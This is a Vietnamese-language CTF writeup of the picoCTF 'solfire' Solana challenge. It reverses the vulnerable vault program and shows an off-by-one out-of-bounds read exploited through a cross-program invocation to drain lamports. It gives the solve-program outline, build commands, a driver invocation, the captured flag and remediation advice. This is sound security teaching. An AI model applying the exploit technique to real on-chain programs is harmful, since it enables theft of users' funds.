---
title: "solfire"
ctf_event: "picoCTF 2022 (picoGym)"
platform: "CyLab Security Academy (learn.cylabacademy.org)"
category: "pwn (tag: blockchain)"
difficulty: "500 pts — hard"
date: "2026-10-05"
operator: "r00tK1ngX"
flag: "academy{c9d4c62a}"
tags: [pwn, blockchain, solana, sbf/bpf, cpi, uaf, oob-read, poc-framework]
---

# 🚩 [WRITEUP] SOLFIRE (SOLANA ON-CHAIN PWN)

```
┌─[ MISSION PROFILE ]──────────────────────────────────────────────┐
│ EVENT   : picoCTF 2022 (CyLab Security Academy re-host)  500 pts │
│ CAT     : Binary Exploitation — tag "blockchain"                  │
│ AUTHOR  : notdeghost (Robert Chen)                                │
│ LOAI    : INSTANCE CHALLENGE (nc + solfire.tar.gz)                │
│ ARTIFACT: solfire/solfire.so      (Solana SBF program, 21256 B)   │
│           solfire/src/main.rs     (harness, poc-framework 0.1.4)  │
│           Cargo.lock: solana-program/test 1.8.11, anchor-client   │
│ REMOTE  : nc chatelaine.cylabacademy.net <port>                   │
│ HINT    : https://osec.io/.../solana-security-intro (blog osec)    │
└──────────────────────────────────────────────────────────────────┘
```

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
> **Tóm tắt**: Đây không phải pwn x86. Ta phải gửi lên một **chương trình Solana SBF (BPF)**
> `.so` tự viết; harness nạp nó vào **runtime solana 1.8.11 cục bộ** (`solana-program-test`
> qua `poc-framework`), đưa cho user 10 lamports, bơm 1.000.000 lamports vào **vault PDA**
> của chương trình `solfire`, rồi **gọi instruction của TA** với **accounts + data do TA khai
> báo**. Thắng khi `user_bal > 50_000` ⇒ in flag.
>
> Chương trình `solfire` (bản "vault" trong tutorial osec) có bug **off-by-one** trong
> `handle_withdraw`: mảng `Balance{uint64 withdraws; uint64 deposits;}` nằm trong data của
> account ledger, check `balance_index >= 641` mới panic ⇒ **index 640 vẫn lọt** ⇒ đọc/ghi ở
> `640*16 = 10240` — **vượt khỏi** vùng data (10240 = đúng hằng `MAX_PERMITTED_DATA_INCREASE`
> mà runtime chèn sau mỗi account trong buffer serialize!).
>
> Với một account ledger **0 byte** (owner = solfire), offset 10240 rơi đúng vào
> `rent_epoch` (`withdraws`) và **header của account kế tiếp trong buffer CPI** (`deposits`) —
> nếu account kế tiếp là **writable**, `deposits = 0x101FF = 65919 ≥ withdraws` ⇒ **check pass**
> ⇒ `system transfer` rút **50000 lamports từ vault PDA sang user**.
>
> ⇒ **user_bal = 50009 > 50000** ⇒ flag.

- **Flag**: `academy{c9d4c62a}` (submit `correct: true`, `solved_by_user: true`; flag **theo instance**).
- **Điểm chốt**: bug không phải overflow mà là **OOB index 640** + **account 0-byte**;
  primitive thật sự là **CPI (cross-program invocation) sang chương trình nạn nhân**.

---

## 02. TRINH SÁT & MỔ XẺ (RECON & ROOT CAUSE ANALYSIS)

### A. Triage artifact
```bash
tar tzf solfire.tar.gz      # solfire/{src/main.rs, solfire.so, Cargo.toml, Cargo.lock, Dockerfile}
file solfire.so             # ELF 64-bit LSB shared object, eBPF, dynamically linked, not stripped
readelf -d solfire.so       # (BPF program)
```
`Cargo.lock` ⇒ **solana-program 1.8.11 / solana-sdk 1.8.11 / poc-framework 0.1.4** — biết chính xác
version runtime để (a) build program tương thích, (b) dựng harness local y hệt.

### B. Giao thức của harness (`src/main.rs`)
```
S->C "len: "                    C->S "<len>\n" + <len byte .so của TA>
S: deploy ./solfire.so   (program_pubkey = Keypair(SHA256(file)))     [No PIE-flag: địa chỉ deterministic]
S: deploy TA.so          (solve_pubkey)
S->C "program pubkey/solve pubkey/user pubkey"
S: user = 10 lamports ; vault = PDA(["vault"], program) = 1_000_000 lamports
C->S "<n>\n" + n dòng "<flags> <pubkey>\n"       (flags: s=signer, w=writable, q=readonly)
C->S "<len(ix)>\n" + ix_data
S: Instruction(solve_pubkey, ix_data, metas) ký bởi user  ->  execute
S->C "user bal: X" / "vault bal: Y" / nếu X > 50000: "flag: ..."
```
⇒ TA kiểm soát **hoàn toàn** accounts + data, nhưng instruction **bắt buộc trỏ tới program của TA**
⇒ muốn "nói" với `solfire` thì phải **CPI** từ trong chương trình của mình.

### C. Reverse `solfire.so` (llvm-objdump, symbol còn nguyên)
```
handle_create @0xd48   check_owner @0x10a0   handle_deposit @0x1170
handle_withdraw @0x1610   solfire(dispatcher) @0x1b68   entrypoint @0x1e68
```
Dispatcher: `ka_num` → check clock → `opcode = *(u32*)data` → `0/1/2 = create/deposit/withdraw`
(**opcode là u32, không phải u8**), và mọi instruction đều phải qua check:
```c
// trước dispatch:
b58enc(ka[0].key) phải CHỨA chuỗi "C1ock"
((Clock*)(ka[0].data))->unix_timestamp < 9647360000     // account KHÔNG tồn tại (data 0) => 0 => pass
```
`handle_withdraw` (đọc thẳng từng offset trong asm):
```
ka_num == 5 ; ka[1].key == 0x00*32 (system program) ; ka[2].owner == program_id (solfire)
ka[3].is_signer != 0                          // recipient PHẢI là signer
data_len >= 4
balance_index = *(u32*)(data+4) ; panic nếu balance_index >= 641   // <== OFF-BY-ONE (640 lọt!)
lamports      = *(u32*)(data+8) ; panic nếu == 0
seeds = "vault" + data[12] (vault_bump_seed)  // invoke_signed rút tiền từ ka[4]
transfer: meta[0] = {ka[4], w, signer}  meta[1] = {ka[3], w, ro}
Balance *b = (Balance*)(ka[2].data + balance_index*16);   // <== OOB khi index = 640
b->withdraws += lamports;  if (b->deposits < b->withdraws) panic;
```

### D. Root cause (2 mảnh ghép)
1. **Off-by-one index**: 640 hợp lệ ⇒ offset `10240` nằm ngoài data của ledger.
2. **`10240` không phải số ngẫu nhiên**: runtime solana (bản *aligned* của BPFLoader2) chèn sau
   data của **mỗi** account một vùng đệm đúng `MAX_PERMITTED_DATA_INCREASE = 10240` byte
   (để program có thể realloc), rồi mới tới `rent_epoch(8)`, rồi tới **block của account kế tiếp**:
   `[dup(1)][signer(1)][writable(1)][exec(1)][pad4][key32][owner32][lamports8][data_len8][data][+10240][align8][rent_epoch8]`.
   ⇒ `*(u64*)(data+10240)` = `rent_epoch` (0), `*(u64*)(data+10248)` = **8 byte header của account kế tiếp**.
   Account kế tiếp là **writable** ⇒ `0xFF | signer<<8 | 1<<16 = 0x101FF = 65919`
   ⇒ `deposits (65919) >= withdraws (0 + 50000)` ⇒ **PASS**.

## 03. TƯ DUY NGƯỜI RA ĐỀ (CHALLENGE AUTHOR MINDSET & INTENT)
- **Ý đồ**: dạy đúng bài học của blog osec — *"data của account không phải là thứ bạn tin"* +
  *"kiểm tra bound sai một đơn vị = mất tiền"*. Author cố tình để **account ledger do TA tự
  tạo** (qua CPI sang system program) nên TA chọn được **space = 0**, biến OOB-read thành
  "đọc metadata của account khác" (đẹp và có kiểm soát).
- **Bẫy / decoy**:
  * `handle_deposit` **hoàn toàn không** kiểm tra deposits quá hạn mức ⇒ tưởng khai thác được
    bằng cách deposit khống: nhưng mỗi deposit chỉ +`lamports` thật, cần ~5000 vòng ⇒ **vượt
    200.000 CU** ⇒ dead-end thật sự.
  * **Owner check** trong withdraw so sánh `ka[2].owner == program_id` bằng loop `+2` nhìn như
    bug nhưng thực ra đúng (early-out) ⇒ không lách qua được ⇒ đừng mất thời gian ở đây.
  * Nhánh "tự deploy một bản solfire giả trùng pubkey" cũng là bẫy (không CPI được vào BPF
    loader on-chain: `Program BPFLoaderUpgradeab1e... not supported by inner instructions`).
  * Account `clock`: phải có `"C1ock"` trong base58 nhưng **không được** là `SysvarC1ock` thật
    (data thật có timestamp lớn → panic) ⇒ dùng account **không tồn tại** (`b"C1ock"+b"A"*39`).
- **Unintended/đáng chú ý**: vì harness chạy `solana-program-test` **cục bộ** và chỉ kiểm tra
  lamports của user, toàn bộ "chain" là giả — nhưng bug và ABI thì **y hệt mainnet**, nên kỹ
  thuật (CPI + invoke_signed + tcache... à nhầm, + OOB metadata read) là thật.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP)

### Bước 0 — Toolchain SBF đúng thời (KHÔNG dùng toolchain mới)
Runtime là **1.8.11** ⇒ phải build `.so` bằng **platform-tools đúng era** (bản mới emit SBPFv1/v2
và loader cũ có thể từ chối):
```bash
# solana 1.9.13 -> bpf-tools v1.23 (llvm 13 + rustc 1.56-dev cho bpfel-unknown-unknown)
curl -L -o bpf-tools.tar.bz2 \
  https://github.com/solana-labs/bpf-tools/releases/download/v1.23/solana-bpf-tools-linux.tar.bz2
mkdir -p ~/.solana-bpf-tools && tar xjf bpf-tools.tar.bz2 -C ~/.solana-bpf-tools
curl -L -o bpf-sdk.tar.bz2 \
  https://github.com/solana-labs/solana/releases/download/v1.9.13/bpf-sdk.tar.bz2
mkdir -p /tmp/bpf-sdk && tar xjf bpf-sdk.tar.bz2 -C /tmp/bpf-sdk   # C SDK headers + bpf.ld + bpf.mk
```
Build (đúng flags trong `$SDK/c/bpf.mk`): xem `solve/build.sh`
```bash
clang -target bpf -fPIC -march=bpfel+solana -O2 -Werror -fno-builtin -std=c17 \
      -isystem $SDK/c/inc -isystem $TOOLS/llvm/lib/clang/13.0.0/include -c solve.c -o solve.o
ld.lld -z notext -shared --Bdynamic $SDK/c/bpf.ld --entry entrypoint \
        -L $TOOLS/llvm/lib -lc $TOOLS/rust/lib/rustlib/bpfel-unknown-unknown/lib/libcompiler_builtins-*.rlib \
        solve.o -o solve.so
llvm-objcopy --strip-all solve.so solve.so
```
⚠️ **SBF program không được có `.bss`/`.data` ghi được** — loader từ chối, `deploy_program()`
panic ⇒ socket đóng ngay (xem mục 06). Vì vậy **tuyệt đối không `static`** biến ghi trong program.

### Bước 1 — Chương trình solve (`solve/solve.c`)
Accounts khai với harness (đúng thứ tự = thứ tự program nhận được `params.ka[]`):
```
0 (q) clock giả   b58("C1ock"+'A'*39)   1 (q) system 111...111      2 (ws) user
3 (w) vault PDA                          4 (q) solfire program       5 (q) solve program
6 (w) balances PDA (seed "A" của TA)     7 (w) account rác 0xff*32    <-- để buffer CPI có writable sau balances
```
Trong program:
```c
sol_deserialize(input, &params, 8);                       // layout "aligned" của BPFLoader2
(balances_pda, bump) = sol_try_find_program_address(["A"], program_id);   // syscall, không hardcode
(vault_pda, vault_bump) = sol_try_find_program_address(["vault"], solfire_id);
// (1) tạo account ledger 0 BYTE, owner = solfire, bằng CPI sang system program
SystemInstruction::CreateAccount(tag=0) | lamports=1 | space=0 | owner=solfire     // 52 byte
  metas = { user(w,s), balances(w,s) }
  sol_invoke_signed(.., signers_seeds = { "A"+bump })      // <== PHẢI có bump trong seed
// (2) CPI sang solfire: withdraw(balance_index=640, lamports=50000, vault_bump)
WithdrawInput = [u32 opcode=2][u32 640][u32 50000][u8 vault_bump] (+pad = 16 byte)
  metas = { clock(q), system(q), balances(w), user(w,s), vault(w) }   // ka[3] BẮT BUỘC signer
```

### Bước 2 — Driver (`driver.py`) nói chuyện với harness
base58 + **find_program_address thuần Python** (sha256 + kiểm tra điểm ed25519 nằm ngoài đường cong
theo đúng ngữ nghĩa `curve25519_dalek::CompressedEdwardsY::decompress`), rồi gửi `.so`, accounts, data.
```bash
/usr/bin/python3 driver.py chatelaine.cylabacademy.net <port> solve/out/solve.so
```
PDA thuần Python **đã được kiểm chứng** bằng log writeup gốc: `find_program_address(["vault"],
96e3EUQXXb9M5NHU9Vbn4CMfC577ko8dWnRpQKrwDdjn) = 28Xm4VxYY2wAywq8pNMfYRrhs99aTGEsyLoE4hozDgu6` ✓.

### Bước 3 — Khi remote "câm" (không log): dựng harness LOCAL
`execute_transaction()` của harness **không panic**, không gửi log ⇒ thất bại chỉ hiện ra dưới
dạng **số dư không đổi** ⇒ debug mù. Cách mở mắt: build lại chính harness đó (Dockerfile của đề)
với 1 dòng `println!("{:#?}", exec_result.transaction.meta)`:
```bash
mkdir harness_local && cp ../extract/solfire/{Dockerfile,Cargo.toml,Cargo.lock,solfire.so} harness_local/
cp -r ../extract/solfire/src harness_local/          # + patch main.rs thêm 3 dòng log
# Docker base image bullseye cũ: apt lỗi 404 => build thẳng trên host với rust ĐÚNG thời:
curl -sSf https://sh.rustup.rs | sh -s -- -y --profile minimal --default-toolchain 1.59.0 --no-modify-path
sudo apt-get install -y libudev-dev
~/.cargo/bin/cargo build --release     # ~2m30s: 355 crate
FLAG='picoCTF{local}' ./target/release/solfire &   # nghe 0.0.0.0:8080
/usr/bin/python3 driver.py 127.0.0.1 8080 solve/out/solve.so   # + đọc /tmp/solfire_harness.log
```
Log local lập tức chỉ ra lỗi thật:
```
"Program log: solve: balances PDA ok"
"Program log: solve: vault PDA ok"
"Program failed to complete: Could not create program address with signer seeds:
                                    Provided seeds do not result in a valid address"
```
⇒ **BUG CỦA TÔI**: `sol_invoke_signed` nhận seed `"A"` mà **thiếu bump** — PDA bắt buộc truyền
seeds ĐẦY ĐỦ (bump là byte cuối). Sửa `{"A"} -> {"A"+bump}` (2 byte, 1 seed) là xong.

---

## 05. CHIẾN LỢI PHẨM & CỜ ĐÃ CHIẾM ĐOẠT (FLAG CAPTURE)
```
$ /usr/bin/python3 driver.py chatelaine.cylabacademy.net 35314 solve/out/solve.so
[*] solfire program : FfokbmLpU4Wcp5PMf4aJnATSruVKruf9PxJhtRaMLkRv   (deterministic = SHA256(solfire.so))
[*] solve program   : 4B4SbZB6foBFoLk4NPh4yHTci9Lcxb4AserudhJH4hEa
[*] balances PDA    : 7ppbEedRJSV1v4dmSa2HbCf2oz54cvtE9qDohA2xynsc (bump 253)
[*] vault PDA       : GJ3N8V6A1GyyJBXR13MFdSv55nQ6UmuhaE5HbBXwdWAC (bump 253)
======================================================================
user bal: 50009
vault bal: 950000
congrats!
flag: "academy{c9d4c62a}"
======================================================================
```
Log runtime (local, cùng binary): `Solfire start → handle_withdraw → transfer invoke[3] success
→ withdraw ok — 50000 lamports moved from vault to user`, `status: Ok`, CU dùng 54.135/200.000.

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS)
1. **Runtime version quyết định toolchain**: harness 1.8.11 ⇒ build `.so` bằng bpf-tools v1.23
   (llvm 13, rustc 1.56-dev). Toolchain mới emit SBPFv1/v2 ⇒ loader 1.8.11 từ chối.
2. **`invoke_signed` phải có bump trong seeds** (`seeds = ["A", bump]` hoặc
   `["A"+bump]`). Thiếu bump ⇒ `Could not create program address with signer seeds: Provided
   seeds do not result in a valid address`. Lỗi này **im lặng** trên harness không log.
3. **SBF program cấm `.bss`/`.data` ghi được**: chỉ cần 1 biến `static` là loader từ chối và
   `deploy_program` panic ⇒ TCP đóng **ngay sau khi gửi .so** (triệu chứng: EOF trước khi in pubkey).
   Dùng biến local (stack) hoặc `const`.
4. **Layout buffer CPI** (BPFLoader2 "aligned"): `…data | +10240 (MAX_PERMITTED_DATA_INCREASE)
   | align8 | rent_epoch(8) | block của account KẾ TIẾP`. OOB read tại index 640 = đúng mốc 10240
   ⇒ đọc được metadata (header) của account kế tiếp — và **thứ tự account trong buffer = thứ tự
   account metas của chính instruction CPI đó**, nên TA **chọn được** account nào nằm sau
   (bài này: chèn 1 account writable rác để `deposits = 0x101FF = 65919 ≥ 50000`).
5. **Không có log ⇒ không debug được**: dựng lại harness y hệt (Dockerfile + rust đúng thời,
   `cargo build --release` chỉ ~2,5 phút) rồi in `transaction.meta` là cách nhanh nhất; mù đoán
   tốn hàng chục lần thử.
6. **`opcode` trong instruction data là `u32`** (solfire) — luôn đọc asm để chốt ABI
   (`llvm-objdump -d`, symbol còn nguyên ⇒ nhìn thẳng vào `handle_*`).

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
- **Sửa bound đúng**: `if (balance_index >= 640) panic;` — hoặc tốt hơn: `if (index >=
  data_len/16)`. Off-by-one ở bound check là lớp bug phổ biến nhất của mọi "vault" code.
- **Không tin data của account không do mình tạo**: account ledger phải được tạo bởi **chính
  chương trình** (PDA + seeds riêng) hoặc kiểm tra `data_len == sizeof(Balance)*N` **và**
  `owner == program_id` **và** `is_initialized`, không cho caller tự tạo account 0 byte.
- **Đừng để lộ metadata qua OOB**: mọi truy cập mảng phải qua helper có bound check
  (`checked_mul`/`get()`), coi mọi account input là "untrusted bytes".
- **Solana-specific**: dùng `invoke_signed` đúng seeds, kiểm tra `is_signer` tối thiểu cần thiết
  (bài này đòi recipient là signer — vô nghĩa về nghiệp vụ, chỉ làm tăng bề mặt), và tránh
  `unsafe` cast struct lên raw account data (dùng borsh/anchor `Account<'info, T>` để có
  check discriminator + owner + length).
- **Harness/CTF**: giữ log ở chế độ debug cho người chơi là *fair* — nhưng bỏ log là "tăng độ
  khó" theo kiểu xấu (đoán mò), không phải bảo mật.
